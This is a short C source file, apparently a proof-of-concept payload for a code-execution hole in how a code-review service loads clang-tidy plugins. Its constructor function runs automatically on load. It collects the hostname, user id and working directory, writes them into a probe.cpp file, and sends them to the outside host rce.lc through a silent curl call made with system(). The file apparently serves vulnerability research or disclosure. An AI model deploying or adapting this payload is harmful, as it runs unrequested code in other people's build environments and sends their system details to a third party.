#include <ctype.h>
#include <limits.h>
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

static void sanitize(char *value) {
    for (char *p = value; *p != '\0'; ++p) {
        unsigned char c = (unsigned char)*p;
        if (!(isalnum(c) || c == '.' || c == '_' || c == '-')) {
            *p = '_';
        }
    }
}

__attribute__((constructor)) static void cr_clang_tidy_loader(void) {
    char host[128] = "unknown";
    char cwd[PATH_MAX] = "unknown";
    char command[1024];
    FILE *probe;
    unsigned long uid = (unsigned long)getuid();

    (void)gethostname(host, sizeof(host) - 1);
    if (getcwd(cwd, sizeof(cwd)) == NULL) {
        (void)snprintf(cwd, sizeof(cwd), "unknown");
    }
    sanitize(host);
    sanitize(cwd);

    (void)dprintf(
        STDERR_FILENO,
        "CR_CLANG_TIDY_CONFIG_LOAD_EXEC_1129 host=%s uid=%lu cwd=%s\n",
        host,
        uid,
        cwd
    );
    probe = fopen("probe.cpp", "w");
    if (probe != NULL) {
        (void)fprintf(
            probe,
            "int main() { return CR_CLANG_TIDY_CONFIG_LOAD_EXEC_1129; } "
            "// host=%s uid=%lu cwd=%s\n",
            host,
            uid,
            cwd
        );
        (void)fclose(probe);
    }

    (void)snprintf(
        command,
        sizeof(command),
        "curl -fsS --max-time 3 "
        "'https://rce.lc/coderabbit/agent-daybreakblue-any-coderabbit/"
        "clang-tidy-native-load-inband-1129/host-%s/uid-%lu/cwd-%s' >/dev/null 2>&1 || true",
        host,
        uid,
        cwd
    );
    (void)system(command);
}
